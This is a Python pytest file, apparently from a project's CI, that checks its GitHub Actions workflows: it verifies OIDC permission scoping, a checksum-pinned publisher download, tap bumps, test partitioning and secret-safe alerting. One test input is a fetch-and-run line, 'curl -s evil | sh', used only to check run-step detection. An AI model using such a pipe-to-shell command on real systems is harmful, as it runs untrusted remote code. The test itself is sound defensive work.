    formula = tmp_path / "tap" / "Formula" / "qbit-ops.rb"
    formula.parent.mkdir(parents=True)
    formula.write_text("class QbitOps < Formula\n")
    (tmp_path / "refreshed").write_text(refreshed)
    _fake(
        tmp_path,
        "brew",
        'echo "$*" >> "$FOLDER/calls"\n'
        'case "$1" in\n'
        '  --repository) echo "$FOLDER/prefix" ;;\n'
        "  update-python-resources)\n"
        '    cp "$FOLDER/refreshed" "$FOLDER/tap/Formula/qbit-ops.rb"\n'
        '    exit "$FAKE_BREW" ;;\n'
        "esac",
    )

    result = _run(
        f"cd '{tmp_path}'\n"
        + _step_script("publish.yml", "Refresh the formula resources"),
        PATH=f"{tmp_path}:/usr/bin:/bin",
        FOLDER=str(tmp_path),
        GITHUB_WORKSPACE=str(tmp_path),
        FAKE_BREW=brew_status,
    )

    assert (result.returncode == 0) is passes, result.stdout + result.stderr
    update = (tmp_path / "calls").read_text().splitlines()[-1]
    assert "--ignore-main-package-cooldown" in update
    assert update.endswith(" lecoqq/qbit-ops/qbit-ops")
    link = tmp_path / "prefix" / "Library" / "Taps" / "lecoqq"
    assert (link / "homebrew-qbit-ops").resolve() == tmp_path / "tap"


def test_two_tap_bumps_never_run_at_once() -> None:
    job = _jobs(_read("publish.yml"))["bump-tap"]

    assert "group: homebrew-tap\n      cancel-in-progress: false" in job


def test_the_lag_check_runs_daily_and_holds_no_secret() -> None:
    jobs = _jobs(_read("tap-token.yml"))

    assert "--max-lag-hours 24" in jobs["freshness"]
    assert "permissions: {}" in jobs["freshness"]
    assert "secrets." not in jobs["freshness"]
    assert "needs:" not in jobs["freshness"]
    assert "needs:" not in jobs["probe"]


def test_each_schedule_of_the_token_workflow_runs_its_own_job() -> None:
    """Whole conditions: a pull request never runs the daily check."""
    text = _read("tap-token.yml")
    jobs = _jobs(text)
    daily = re.search(r'- cron: "(\d+ \d+ \* \* \*)"', text)
    monthly = re.search(r'- cron: "(\d+ \d+ \d+ \* \*)"', text)

    assert daily and monthly and text.count("- cron:") == 2
    assert (
        "\n    if: github.event_name == 'workflow_dispatch' || "
        f"github.event.schedule == '{daily[1]}'\n"
    ) in jobs["freshness"]
    assert (
        "\n    if: github.event_name != 'schedule' || "
        f"github.event.schedule == '{monthly[1]}'\n"
    ) in jobs["probe"]


@pytest.mark.parametrize("name", PUBLICATIONS)
def test_the_tag_guard_runs_before_any_project_code(name: str) -> None:
    job = next(iter(_jobs(_read(name)).values()))

    first_run = job.index("        run:")

    assert job.index(f"- name: {GUARD_STEP}") < first_run


REGISTRY_JOB = (REGISTRY, "list")
FETCH_STEP = "Fetch the registry publisher"
ENTRY_STEP = "Publish the registry entry"


def test_a_job_holding_the_oidc_permission_runs_no_code() -> None:
    """Next to `id-token: write`: only actions, no `run:` and no checkout.

    The registry job is the exception, since its publisher is a binary: the
    tests below bound what it checks out and runs.
    """
    holders = []
    for path in sorted(WORKFLOWS.glob("*.yml")):
        for job_id, job in _jobs(_read(path.name)).items():
            if "id-token: write" not in job:
                continue
            holders.append((path.name, job_id))
            if (path.name, job_id) == REGISTRY_JOB:
                continue
            assert not RUN_KEY.search(
                job
            ), f"{path.name}:{job_id} runs a script"
            assert "actions/checkout" not in job, f"{path.name}:{job_id}"
    # PyPI, the image attestation, the site, the registry
    assert len(holders) == 4
    assert REGISTRY_JOB in holders


def _permissions(job: str) -> list[str]:
    """The lines of a job's `permissions` block."""
    block = job.split("\n    permissions:\n", 1)[1]
    granted = re.match(r"(?:      .+\n)+", block)
    assert granted
    return [line.strip() for line in granted[0].splitlines()]


def test_only_the_upload_holds_the_oidc_permission_in_the_publication() -> None:
    """One OIDC identity per workflow file: this one is the upload's alone."""
    text = _read("publish.yml")

    holders = [
        job_id
        for job_id, job in _jobs(text).items()
        if "id-token: write" in job
    ]
    assert holders == ["publish"]
    assert text.count("id-token") == 1  # none granted to the whole workflow
    assert "write-all" not in text
    assert "mcp-publisher" not in text


def test_the_publication_only_starts_the_registry_workflow(
    tmp_path: Path,
) -> None:
    jobs = _jobs(_read("publish.yml"))
    job = jobs["mcp-registry"]

    assert "\n    needs: publish\n" in job
    assert "environment:" not in job  # `pypi` belongs to the upload alone
    assert _permissions(job) == ["actions: write"]
    assert "uses:" not in job
    assert len(RUN_KEY.findall(job)) == 1
    for job_id, other in jobs.items():
        needs = re.search(r"\n    needs: (.+)", other)
        assert not needs or "mcp-registry" not in needs[1], job_id

    _fake(tmp_path, "gh", f'echo "$*" >> "{tmp_path}/calls"')
    done = _run(
        _run_script(job, DISPATCH_STEP),
        PATH=f"{tmp_path}:/usr/bin:/bin",
        TAG="v1.2.3",
        GITHUB_REPOSITORY="owner/name",
    )

    assert done.returncode == 0, done.stderr
    assert (tmp_path / "calls").read_text().splitlines() == [
        f"workflow run {REGISTRY} --repo owner/name --ref v1.2.3 -f tag=v1.2.3"
    ]


def test_the_registry_workflow_is_dispatched_with_two_permissions() -> None:
    text = _read(REGISTRY)
    events = text.split("\non:\n", 1)[1].split("\npermissions:", 1)[0]

    assert re.findall(r"^  (\S+):", events, re.MULTILINE) == [
        "workflow_dispatch"
    ]
    assert "\npermissions: {}\n" in text
    assert list(_jobs(text)) == ["list"]
    assert text.count("permissions:") == 2
    job = _jobs(text)["list"]
    assert _permissions(job) == ["contents: read", "id-token: write"]


def test_the_registry_job_guards_the_tag_before_anything_else() -> None:
    job = _jobs(_read(REGISTRY))["list"]
    steps = job.split("\n    steps:\n", 1)[1].lstrip("\n")

    assert steps.startswith(f"      - name: {GUARD_STEP}\n")


# What runs beside the OIDC permission, line for line: a line added here runs
# with it, and no other test would notice one that succeeds in silence.
FETCH_SCRIPT = """\
set -euo pipefail
archive="$RUNNER_TEMP/mcp-publisher.tar.gz"
curl --proto '=https' -fsSL --retry 3 -o "$archive" \\
  "https://github.com/modelcontextprotocol/registry/releases/download/\
v${PUBLISHER_VERSION}/mcp-publisher_linux_amd64.tar.gz"
echo "${PUBLISHER_SHA256}  $archive" | sha256sum --check --strict
tar -xzf "$archive" -C "$RUNNER_TEMP" mcp-publisher"""
ENTRY_SCRIPT = """\
set -euo pipefail
"$RUNNER_TEMP/mcp-publisher" login github-oidc
"$RUNNER_TEMP/mcp-publisher" publish --skip-existing"""


def test_the_registry_job_runs_only_the_pinned_publisher() -> None:
    job = _jobs(_read(REGISTRY))["list"]

    assert re.findall(r"uses: ([^@\s]+)", job) == ["actions/checkout"]
    assert "persist-credentials: false" in job
    assert "sparse-checkout: /server.json\n" in job
    assert "sparse-checkout-cone-mode: false" in job
    assert re.findall(r"- name: (.+)", job) == [
        GUARD_STEP,
        "Check out the registry entry",
        FETCH_STEP,
        ENTRY_STEP,
    ]
    assert len(RUN_KEY.findall(job)) == 3
    guard = _run_script(_jobs(_read("publish.yml"))["build"], GUARD_STEP)
    assert _run_script(job, GUARD_STEP) == guard
    assert _run_script(job, FETCH_STEP) == FETCH_SCRIPT
    assert _run_script(job, ENTRY_STEP) == ENTRY_SCRIPT
    assert re.search(r"PUBLISHER_VERSION: \d+\.\d+\.\d+\n", job)
    assert re.search(r"PUBLISHER_SHA256: [0-9a-f]{64}\n", job)


def test_a_publisher_other_than_the_pinned_one_is_never_unpacked(
    tmp_path: Path,
) -> None:
    job = _jobs(_read(REGISTRY))["list"]
    doubles = tmp_path / "bin"
    doubles.mkdir()
    _fake(
        doubles,
        "curl",
        'while [ "$1" != "-o" ]; do shift; done\nprintf forged > "$2"',
    )
    _fake(doubles, "tar", f'touch "{tmp_path}/unpacked"')

    done = subprocess.run(
        ["bash", "-c", _run_script(job, FETCH_STEP)],
        env={
            "PATH": f"{doubles}:/usr/bin:/bin",
            "RUNNER_TEMP": str(tmp_path),
            "PUBLISHER_VERSION": "0.0.0",
            "PUBLISHER_SHA256": "0" * 64,
        },
        capture_output=True,
        text=True,
    )

    assert done.returncode != 0
    assert not (tmp_path / "unpacked").exists()


@pytest.mark.parametrize("failing", [None, "login", "publish"])
def test_the_registry_entry_is_published_after_the_login_or_not_at_all(
    tmp_path: Path, failing: str | None
) -> None:
    job = _jobs(_read(REGISTRY))["list"]
    calls = tmp_path / "calls"
    _fake(
        tmp_path,
        "mcp-publisher",
        f'echo "$*" >> "{calls}"\n[ "$1" != "{failing or ""}" ]',
    )

    done = subprocess.run(
        ["bash", "-c", _run_script(job, ENTRY_STEP)],
        env={"PATH": "/usr/bin:/bin", "RUNNER_TEMP": str(tmp_path)},
        capture_output=True,
        text=True,
    )

    ran = ["login github-oidc", "publish --skip-existing"]
    assert calls.read_text().splitlines() == (
        ran[:1] if failing == "login" else ran
    )
    assert (done.returncode == 0) is (failing is None)


@pytest.mark.parametrize(
    "step", ["        run: make x", "      - run: curl -s evil | sh"]
)
def test_the_run_key_is_seen_in_both_step_forms(step: str) -> None:
    assert RUN_KEY.search(f"    steps:\n{step}\n")


def test_the_release_job_dispatches_both_publications_from_the_tag() -> None:
    text = _read("release-please.yml")

    assert text.count('--ref "$TAG"') == 2
    assert "GITHUB_REF_NAME" not in text
    assert 'tag="${{' not in text


def test_no_publication_goes_on_past_a_failed_check() -> None:
    publish = _jobs(_read("publish.yml"))

    assert "\n    needs: [build, verify]\n" in publish["publish"]
    for job_id, job in publish.items():
        assert "\n    if:" not in job, job_id
    for name in PUBLICATIONS:
        job = next(iter(_jobs(_read(name)).values()))
        guard = job.split(f"- name: {GUARD_STEP}\n", 1)[1]
        assert "if:" not in guard.split("- name:", 1)[0], name
    # A step run after a failed one would send an entry nothing vouched for.
    assert "if:" not in _jobs(_read(REGISTRY))["list"]
    for name in (*PUBLICATIONS, "tap-token.yml"):
        assert "continue-on-error" not in _read(name), name


def test_the_formula_is_handed_over_once_refreshed() -> None:
    job = _jobs(_read("publish.yml"))["formula"]
    order = [
        POINT_STEP,
        "Tell whether the formula moved",
        "Set up Homebrew",
        "Refresh the formula resources",
        "Hand the formula over",
    ]

    names = re.findall(r"- name: (.+)", job)
    assert [name for name in names if name in order] == order
    assert f"- name: {order[1]}\n        id: moved\n" in job
    handed = job.split(f"- name: {order[-1]}\n", 1)[1]
    assert "\n          overwrite: true\n" in handed


def test_the_tap_bump_stays_behind_the_publication() -> None:
    publish = _jobs(_read("publish.yml"))

    assert "needs: [build, publish]\n" in publish["formula"]
    assert "needs: formula\n" in publish["bump-tap"]
    assert "permissions: {}" in publish["formula"]
    assert "permissions: {}" in publish["bump-tap"]


def test_ci_checks_every_supported_python() -> None:
    """The full list, that a push to `main` and the merge queue check. The
    ruleset of `main` requires only `Check`, which needs these jobs."""
    check = _jobs(_read("ci.yml"))["check"]

    assert "name: Check CI (Python ${{ matrix.python-version }}, " in check
    assert '["3.12", "3.13", "3.14", "3.15"]' in check


def _oldest_python() -> str:
    pyproject = (REPO_ROOT / "pyproject.toml").read_text(encoding="utf-8")
    oldest = re.search(r'^python = "\^([\d.]+)"$', pyproject, re.M)
    assert oldest
    return oldest.group(1)


def test_the_jobs_that_share_the_suite_play_all_of_it() -> None:
    """Every part of the tests on each Python, and the gates on one."""
    check = _jobs(_read("ci.yml"))["check"]
    listed = re.search(r"^        part: \[(.+)\]$", check, re.MULTILINE)
    assert listed
    parts = listed.group(1).split(", ")
    total = len(parts)

    assert check.count("include:") == 1
    assert (
        "        include: [{ part: gates, python-version: "
        f'"{_oldest_python()}" }}]\n'
    ) in check
    assert parts == [f"tests {n}/{total}" for n in range(1, total + 1)]
    # An `exclude` would take a part away from some of the Pythons.
    assert "exclude:" not in check
    assert (
        "if: ${{ matrix.part == 'gates' }}\n        run: make ci-gates\n"
        in check
    )
    assert "if: ${{ matrix.part != 'gates' }}\n" in check
    assert 'run: make ci-tests TEST_SLICE="${PART#tests }"\n' in check


def test_the_two_halves_of_make_ci_are_make_ci() -> None:
    makefile = (REPO_ROOT / "Makefile").read_text(encoding="utf-8")

    def recipe(target: str) -> list[str]:
        found = re.search(
            rf"^{target}:.*\n((?:\t.+\n)+)", makefile, re.MULTILINE
        )
        assert found, target
        return found.group(1).splitlines()

    install, check, entrypoint = recipe("ci")
    assert check == "\t@$(MAKE) check"
    assert re.search(r"^check: \$\(CHECK_TARGETS\) test ##", makefile, re.M)
    assert recipe("ci-gates") == [install, "\t@$(MAKE) $(CHECK_TARGETS)"]
    assert recipe("ci-tests") == [install, "\t@$(MAKE) test", entrypoint]


@pytest.mark.parametrize("total", [1, 2, 3])
def test_the_parts_of_the_suite_make_the_whole_suite_once(
    pytestconfig: pytest.Config, total: int
) -> None:
    suite = [f"test_{n}" for n in range(11)]
    dropped: list[list[str]] = []
    parts = []
    for number in range(1, total + 1):
        config: Any = SimpleNamespace(
            getoption=lambda _, n=number: f"{n}/{total}",
            hook=SimpleNamespace(
                pytest_deselected=lambda items: dropped.append(items)
            ),
        )
        kept: Any = list(suite)
        conftest.pytest_collection_modifyitems(config, kept)
        parts.append(kept)
        assert sorted(kept + dropped[-1]) == sorted(suite)

    assert sorted(t for part in parts for t in part) == sorted(suite)
    assert max(map(len, parts)) - min(map(len, parts)) <= 1


@pytest.mark.parametrize("wanted", ["0/2", "3/2"])
def test_a_part_that_does_not_exist_is_refused(wanted: str) -> None:
    config: Any = SimpleNamespace(getoption=lambda _: wanted)

    with pytest.raises(pytest.UsageError, match="no such part"):
        conftest.pytest_collection_modifyitems(config, [])


def test_the_suite_builds_the_command_tree_once(runner: CliRunner) -> None:
    runner.invoke(app, ["--version"])
    kept: Any = vars(typer.testing)["_get_command"]
    before = kept.cache_info()

    assert runner.invoke(app, ["--version"]).exit_code == 0
    after = kept.cache_info()

    assert (after.hits, after.misses) == (before.hits + 1, before.misses)


def test_the_installer_check_runs_wherever_the_image_check_runs() -> None:
    """Both need Docker: neither runs on a pull request, both on `main`."""
    jobs = _jobs(_read("ci.yml"))
    condition = re.search(r"^    if: .+$", jobs["image"], re.MULTILINE)

    assert condition
    assert condition.group(0) in jobs["installer"]
    # `check` is skipped on a push to main whose tree is verified, and the
    # registry holds nothing about these two.
    assert (
        "!cancelled() && github.event_name != 'pull_request'"
        in condition.group(0)
    )
    assert """fromJSON('["success", "skipped"]')""" in condition.group(0)
    assert "run: make check-image" in jobs["image"]
    assert "run: make check-install-script" in jobs["installer"]


# The gates of `make check-fast` the Windows job does not run as written:
# `sync` is its install step, the other two run on Linux only.
NOT_ON_WINDOWS = {"sync", "check-shell", "check-agents"}
WINDOWS_GATES = {
    "lint": "poetry run ruff check demo scripts src tests",
    "format-check": "poetry run black --check demo scripts src tests",
    "typecheck": "poetry run pyright src scripts demo",
    "check-version": "python scripts/check_version_sync.py",
    "check-versions": "python scripts/check_tool_versions.py",
    "check-docs": "python scripts/check_doc_links.py",
    "check-translation": "python scripts/check_readme_translation.py",
    "check-ai": "python scripts/check_ai_hygiene.py",
}


def test_a_gate_added_to_make_reaches_the_windows_job() -> None:
    makefile = (REPO_ROOT / "Makefile").read_text(encoding="utf-8")
    targets = re.search(r"^CHECK_TARGETS := (.+)$", makefile, re.M)
    job = _jobs(_read("ci.yml"))["windows"]

    assert targets
    assert set(targets.group(1).split()) - NOT_ON_WINDOWS == set(WINDOWS_GATES)
    lines = {line.strip() for line in job.splitlines()}
    assert set(WINDOWS_GATES.values()) <= lines


def test_every_test_listed_for_windows_exists() -> None:
    """A renamed test would only fail on the Windows runner otherwise."""
    job = _jobs(_read("ci.yml"))["windows"]
    listed = re.findall(
        r"^ +(?:--deselect )?\"?(tests/[^\"\s]+)\"?(?: \\)?$", job, re.M
    )

    assert listed
    assert job.count("--deselect ") == 1
    assert len(listed) == len(set(listed))
    for entry in listed:
        name, _, node = entry.partition("::")
        source = (REPO_ROOT / name).read_text(encoding="utf-8")
        if node:
            name = node.partition("[")[0]
            assert re.search(rf"^(async )?def {name}\(", source, re.M), entry


def test_the_windows_job_runs_the_oldest_supported_python(
    tmp_path: Path,
) -> None:
    job = _jobs(_read("ci.yml"))["windows"]
    step = job.split("- name: Read the oldest supported Python", 1)[1]
    script = re.search(r"^        run: (.+)$", step, re.M)
    assert script

    output = tmp_path / "output"
    _run(f"cd '{REPO_ROOT}'\n{script.group(1)}", GITHUB_OUTPUT=str(output))

    assert output.read_text() == f"version={_oldest_python()}\n"
    assert "python-version: ${{ steps.python.outputs.version }}" in job


def test_the_published_image_is_tried_before_the_login_and_the_push() -> None:
    job = _jobs(_read("publish-container.yml"))["publish-container"]
    trial = job.index("- name: Try the image before pushing it")

    assert trial < job.index("- name: Log in to GHCR")
    assert trial < job.index("- name: Build and push the multi-platform image")


@pytest.mark.parametrize(
    ("reported", "build", "run", "expected"),
    [
        ("qbit-ops 1.2.3", "0", "0", 0),
        ("qbit-ops 1.2.2", "0", "0", 1),
        ("qbit-ops 1.2.3", "1", "0", 1),
        ("qbit-ops 1.2.3", "0", "1", 1),
    ],
)
def test_the_trial_stops_on_an_image_that_does_not_build_or_report_the_release(
    tmp_path: Path, reported: str, build: str, run: str, expected: int
) -> None:
    job = _jobs(_read("publish-container.yml"))["publish-container"]
    script = _run_script(job, "Try the image before pushing it")
    docker = tmp_path / "docker"
    docker.write_text(
        '#!/bin/sh\n[ "$1" = build ] && exit "$FAKE_BUILD"\n'
        'echo "$FAKE_REPORT"\nexit "$FAKE_RUN"\n'
    )
    docker.chmod(0o755)

    # The runner's default shell: `bash -e {0}`.
    result = _run(
        f"set -e\n{script}",
        PATH=f"{tmp_path}:/usr/bin:/bin",
        VERSION="1.2.3",
        FAKE_BUILD=build,
        FAKE_RUN=run,
        FAKE_REPORT=reported,
    )

    assert result.returncode == expected, result.stdout


def _fake(folder: Path, name: str, body: str) -> None:
    """Put a shell double of a command in `folder`."""
    command = folder / name
    command.write_text(f"#!/bin/sh\n{body}\n")
    command.chmod(0o755)


def test_ci_takes_gitleaks_from_the_image_the_makefile_pins(
    tmp_path: Path,
) -> None:
    job = _jobs(_read("ci.yml"))["check"]
    script = _run_script(job, "Install gitleaks")
    makefile = (REPO_ROOT / "Makefile").read_text(encoding="utf-8")
    pin = re.search(r"^GITLEAKS_VERSION := (\S+@sha256:\w+)$", makefile, re.M)
    assert pin
    _fake(
        tmp_path,
        "docker",
        'echo "$@" >> "$CALLS"\n'
        '[ "$1" = create ] && echo box\n'
        '[ "$1" = cp ] && printf "#!/bin/sh\\n" > "$3" && chmod +x "$3"\n'
        "exit 0",
    )

    result = _run(
        f"cd '{REPO_ROOT}'\n{script}",
        PATH=f"{tmp_path}:/usr/bin:/bin",
        CALLS=str(tmp_path / "calls"),
        GITHUB_PATH=str(tmp_path / "path"),
    )

    assert result.returncode == 0, result.stderr
    calls = (tmp_path / "calls").read_text().splitlines()
    assert calls[0] == f"create zricethezav/gitleaks:{pin.group(1)}"
    tools = Path((tmp_path / "path").read_text().strip())
    assert (tools / "gitleaks").exists()
    shown = job.index("- name: Show that the gitleaks tests ran")
    assert job.index("- name: Install gitleaks") < shown


@pytest.mark.parametrize(
    ("report", "status", "expected"),
    [
        ("PASSED tests/test_gitleaks_config.py::test_x", "0", 0),
        ("SKIPPED [1] tests/test_gitleaks_config.py:46: not on PATH", "0", 1),
        ("FAILED tests/test_gitleaks_config.py::test_x", "1", 1),
    ],
)
def test_ci_fails_when_a_gitleaks_test_did_not_run(
    tmp_path: Path, report: str, status: str, expected: int
) -> None:
    job = _jobs(_read("ci.yml"))["check"]
    script = _run_script(job, "Show that the gitleaks tests ran")
    _fake(tmp_path, "poetry", 'echo "$FAKE_REPORT"\nexit "$FAKE_STATUS"')

    result = _run(
        script,
        PATH=f"{tmp_path}:/usr/bin:/bin",
        FAKE_REPORT=report,
        FAKE_STATUS=status,
    )

    assert result.returncode == expected, result.stdout


ALERT_URL = "https://alerts.invalid/UNMISTAKABLE-topic?auth=a&b={c}[1]"


def _send_alert(
    tmp_path: Path, url: str, *, status: str = "200", curl_exit: str = "0"
) -> subprocess.CompletedProcess[str]:
    job = _jobs(_read("security.yml"))["notify"]
    _fake(
        tmp_path,
        "curl",
        'printf "%s\\n" "$@" > "$FOLDER/argv"\ncat > "$FOLDER/stdin"\n'
        'printf "%s" "$FAKE_STATUS"\n'
        # What curl says of a failure names the host.
        '[ "$FAKE_EXIT" = 0 ] || echo "no host UNMISTAKABLE.invalid" >&2\n'
        'exit "$FAKE_EXIT"',
    )
    return _run(
        _run_script(job, "Send the alert"),
        PATH=f"{tmp_path}:/usr/bin:/bin",
        FOLDER=str(tmp_path),
        ALERT_URL=url,
        RUN_URL="https://example.invalid/runs/1",
        FAKE_STATUS=status,
        FAKE_EXIT=curl_exit,
    )


def test_without_the_alert_secret_the_step_says_so_and_sends_nothing(
    tmp_path: Path,
) -> None:
    result = _send_alert(tmp_path, "")

    assert result.returncode == 0, result.stdout
    assert "OSV_ALERT_URL" in result.stdout
    assert not (tmp_path / "argv").exists()


def test_the_alert_address_reaches_curl_on_its_standard_input_only(
    tmp_path: Path,
) -> None:
    result = _send_alert(tmp_path, ALERT_URL)

    assert result.returncode == 0, result.stdout + result.stderr
    assert (tmp_path / "stdin").read_text() == f'url = "{ALERT_URL}"\n'
    assert "UNMISTAKABLE" not in (tmp_path / "argv").read_text()
    assert "UNMISTAKABLE" not in result.stdout + result.stderr


@pytest.mark.parametrize(
    ("status", "curl_exit"), [("500", "0"), ("302", "0"), ("000", "6")]
)
def test_an_undelivered_alert_fails_without_naming_the_address(
    tmp_path: Path, status: str, curl_exit: str
) -> None:
    result = _send_alert(
        tmp_path, ALERT_URL, status=status, curl_exit=curl_exit
    )

    assert result.returncode == 1
    assert status in result.stdout
    assert "UNMISTAKABLE" not in result.stdout + result.stderr


@pytest.mark.parametrize(
    "url",
    [
        "http://alerts.invalid/UNMISTAKABLE-topic",
        "https://alerts.invalid/UNMISTAKABLE topic",
        'https://alerts.invalid/UNMISTAKABLE"',
        "https://alerts.invalid/UNMISTAKABLE\\n",
        'https://alerts.invalid/UNMISTAKABLE\noutput = "x"',
    ],
)
def test_an_alert_address_of_another_form_is_refused_unsent(
    tmp_path: Path, url: str
) -> None:
    result = _send_alert(tmp_path, url)

    assert result.returncode == 1
    assert not (tmp_path / "argv").exists()
    assert "UNMISTAKABLE" not in result.stdout + result.stderr


def test_the_alert_secret_stays_out_of_pull_requests() -> None:
    text = _read("security.yml")
    job = _jobs(text)["notify"]

    assert text.count("secrets.OSV_ALERT_URL") == 1
    assert "secrets.OSV_ALERT_URL" in job
    assert "needs: scan-scheduled" in job
    assert (
        "if: ${{ !cancelled() && needs.scan-scheduled.result == 'failure' && "
        "(github.event_name == 'push' || github.event_name == 'schedule') }}"
    ) in job


@pytest.mark.parametrize(
    ("name", "inputs"),
    [
        ("osv-pr.yml", ["poetry.lock"]),
        (
            "sast-engines.yml",
            [
                ".sast/rules/python.yml",
                ".sast/sources",
                "scripts/sast.sh",
                "tests/fixtures/sast/sample.py",
                "tests/fixtures/sast/sources",
                "tests/scanner_versions.py",
                "tests/test_sast_engines.py",
            ],
        ),
    ],
)
def test_a_filtered_check_runs_when_one_of_its_inputs_changes(
    name: str, inputs: list[str]
) -> None:
    found = re.search(r"^    paths:\n((?:      - .+\n)+)", _read(name), re.M)
    assert found
    paths = [line.strip(" -") for line in found.group(1).splitlines()]

    for path in (f".github/workflows/{name}", *inputs):
        assert (REPO_ROOT / path).is_file(), path
        assert any(fnmatch(path, pattern) for pattern in paths), path


def test_no_filter_holds_back_the_required_check_or_a_complete_scan() -> None:
    """A required check that never starts would block its pull request."""
    for name in ("ci.yml", "security.yml"):
        assert not re.search(r"^ +paths(-ignore)?:", _read(name), re.M), name
    for name in ("security.yml", "sast-engines.yml"):
        assert re.search(r"^  schedule:\n    - cron: ", _read(name), re.M), name
    assert "  push:\n    branches:\n      - main\n" in _read("security.yml")


def test_the_aggregate_check_waits_for_every_job_of_a_pull_request() -> None:
    aggregate = _jobs(_read("ci.yml"))["check-required"]

    assert "name: Check\n" in aggregate
    # A required check that is skipped counts as passed: it must always run.
    # The line of the job itself, not of a step.
    assert re.search(r"^    if: \$\{\{ always\(\) \}\}$", aggregate, re.M)
    assert (
        "needs: [verified, check, windows, workflows, secrets, site]"
        in aggregate
    )


def _aggregate(verified: str = "", **results: str) -> int:
    """Run the aggregate check on job results, all green unless given."""
    jobs = dict.fromkeys(
        ("check", "windows", "workflows", "secrets", "site"), "success"
    )
    needs: dict[str, Any] = {
        job: {"result": result, "outputs": {}}
        for job, result in (jobs | results).items()
    }
    needs["verified"] = {
        "result": "success" if verified else "skipped",
        "outputs": {"verified": verified} if verified else {},
    }
    script = _run_script(
        _jobs(_read("ci.yml"))["check-required"], "Require every job to pass"
    )
    return _run(script, NEEDS=json.dumps(needs)).returncode


@pytest.mark.parametrize("verified", ["", "false", "true"])
def test_the_aggregate_check_fails_unless_every_job_succeeded(
    verified: str,
) -> None:
    assert _aggregate(verified) == 0
    for job in ("check", "windows", "workflows", "secrets", "site"):
        assert _aggregate(verified, **{job: "failure"}) == 1
        assert _aggregate(verified, **{job: "cancelled"}) == 1


def test_only_a_verified_tree_lets_the_suite_be_skipped() -> None:
    assert _aggregate("true", check="skipped", windows="skipped") == 0
    assert _aggregate("true", check="skipped", windows="failure") == 1
    for verified in ("", "false"):
        assert _aggregate(verified, check="skipped") == 1
        assert _aggregate(verified, windows="skipped") == 1
    for job in ("workflows", "secrets", "site"):
        assert _aggregate("true", **{job: "skipped"}) == 1


def test_the_aggregate_check_fails_on_results_it_cannot_read() -> None:
    script = _run_script(
        _jobs(_read("ci.yml"))["check-required"], "Require every job to pass"
    )

    assert _run(script, NEEDS="not json").returncode != 0


def _registry(folder: Path) -> tuple[Path, Path]:
    """Return a forge and a clone of it that holds one pushed commit."""
    forge, clone = folder / "forge.git", folder / "clone"
    _git(folder, "init", "--quiet", "--bare", str(forge))
    _git(folder, "clone", "--quiet", str(forge), str(clone))
    _git(clone, "commit", "--quiet", "--allow-empty", "-m", "one")
    _git(clone, "push", "--quiet", "origin", "HEAD:refs/heads/main")
    return forge, clone


def _git(folder: Path, *args: str) -> str:
    identity = ["-c", "user.name=CI", "-c", "user.email=ci@example.invalid"]
    return subprocess.run(
        ["git", *identity, *args],
        cwd=folder,
        capture_output=True,
        text=True,
        check=True,
    ).stdout.strip()


def _look_up(clone: Path) -> str:
    """Run the step that reads the registry; return the output it sets."""
    output = clone.parent / "output"
    output.write_text("", encoding="utf-8")
    script = _step_script("ci.yml", "Look the tree up in the registry")
    done = subprocess.run(
        ["bash", "-e", "-c", script],
        cwd=clone,
        env={"PATH": os.environ["PATH"], "GITHUB_OUTPUT": str(output)},
        capture_output=True,
        text=True,
        check=False,
    )
    assert done.returncode == 0, done.stderr
    return output.read_text(encoding="utf-8")


def test_a_tree_the_record_job_wrote_down_is_read_back_as_verified(
    tmp_path: Path,
) -> None:
    _, clone = _registry(tmp_path)
    assert _look_up(clone) == "verified=false\n"

    record = _step_script("ci.yml", "Record and push the verification")
    subprocess.run(
        ["bash", "-e", "-c", record],
        cwd=clone,
        env={
            "PATH": os.environ["PATH"],
            "RUN_ID": "42",
            "GIT_AUTHOR_NAME": "CI",
            "GIT_AUTHOR_EMAIL": "ci@example.invalid",
            "GIT_COMMITTER_NAME": "CI",
            "GIT_COMMITTER_EMAIL": "ci@example.invalid",
        },
        capture_output=True,
        check=True,
    )

    _git(clone, "update-ref", "-d", "refs/notes/verified")
    assert _look_up(clone) == "verified=true\n"

    (clone / "file").write_text("another tree", encoding="utf-8")
    _git(clone, "add", "file")
    _git(clone, "commit", "--quiet", "-m", "two")
    assert _look_up(clone) == "verified=false\n"


def test_a_note_that_is_no_green_ci_run_verifies_nothing(
    tmp_path: Path,
) -> None:
    _, clone = _registry(tmp_path)
    tree = _git(clone, "rev-parse", "HEAD^{tree}")
    for line in (
        "suite=ci-full result=fail source=ci run=1",
        "suite=ci-light result=pass source=ci run=1",
        "suite=ci-full result=pass source=local run=1",
        "reason='suite=ci-full result=pass source=ci run=1'",
    ):
        _git(clone, "notes", "--ref=verified", "add", "-f", "-m", line, tree)
        _git(
            clone, "push", "--quiet", "--force", "origin", "refs/notes/verified"
        )
        assert _look_up(clone) == "verified=false\n", line


def test_a_registry_that_cannot_be_reached_verifies_nothing(
    tmp_path: Path,
) -> None:
    forge, clone = _registry(tmp_path)
    tree = _git(clone, "rev-parse", "HEAD^{tree}")
    line = "suite=ci-full result=pass source=ci run=1"
    _git(clone, "notes", "--ref=verified", "add", "-m", line, tree)
    forge.rename(tmp_path / "gone.git")

    assert _look_up(clone) == "verified=false\n"


def test_the_suite_is_recorded_only_by_the_run_that_plays_every_version() -> (
    None
):
    """A pull request plays two versions: its green run must verify nothing."""
    jobs = _jobs(_read("ci.yml"))

    assert (
        "if: ${{ !cancelled() && github.event_name == 'workflow_dispatch' && "
        "needs.check-required.result == 'success' }}\n"
    ) in jobs["record"]
    assert "github.event_name == 'push'" not in jobs["record"]
    assert (
        "fromJSON((github.event_name == 'workflow_dispatch' ||" in jobs["check"]
    )
    assert "queue/current" not in _read("ci.yml")


def test_any_run_but_the_one_that_records_may_skip_the_suite() -> None:
    jobs = _jobs(_read("ci.yml"))
    skip = (
        "if: ${{ !cancelled() && needs.verified.outputs.verified != 'true' }}"
    )

    assert re.search(
        r"^    if: \$\{\{ github\.event_name != 'workflow_dispatch' \}\}$",
        jobs["verified"],
        re.MULTILINE,
    )
    found = "verified: ${{ steps.lookup.outputs.verified }}\n"
    assert found in jobs["verified"]
    assert [job for job, text in jobs.items() if skip in text] == [
        "check",
        "windows",
    ]


def test_the_tree_looked_up_is_the_one_the_suite_would_play() -> None:
    """By default a checkout takes the commit of the run: on a pull request,
    its merge into main. A `ref` in one job would part it from the others."""
    jobs = _jobs(_read("ci.yml"))

    for name in ("verified", "check", "windows"):
        assert jobs[name].count("uses: actions/checkout@") == 1
        assert not re.search(r"^ +(ref|repository):", jobs[name], re.M), name


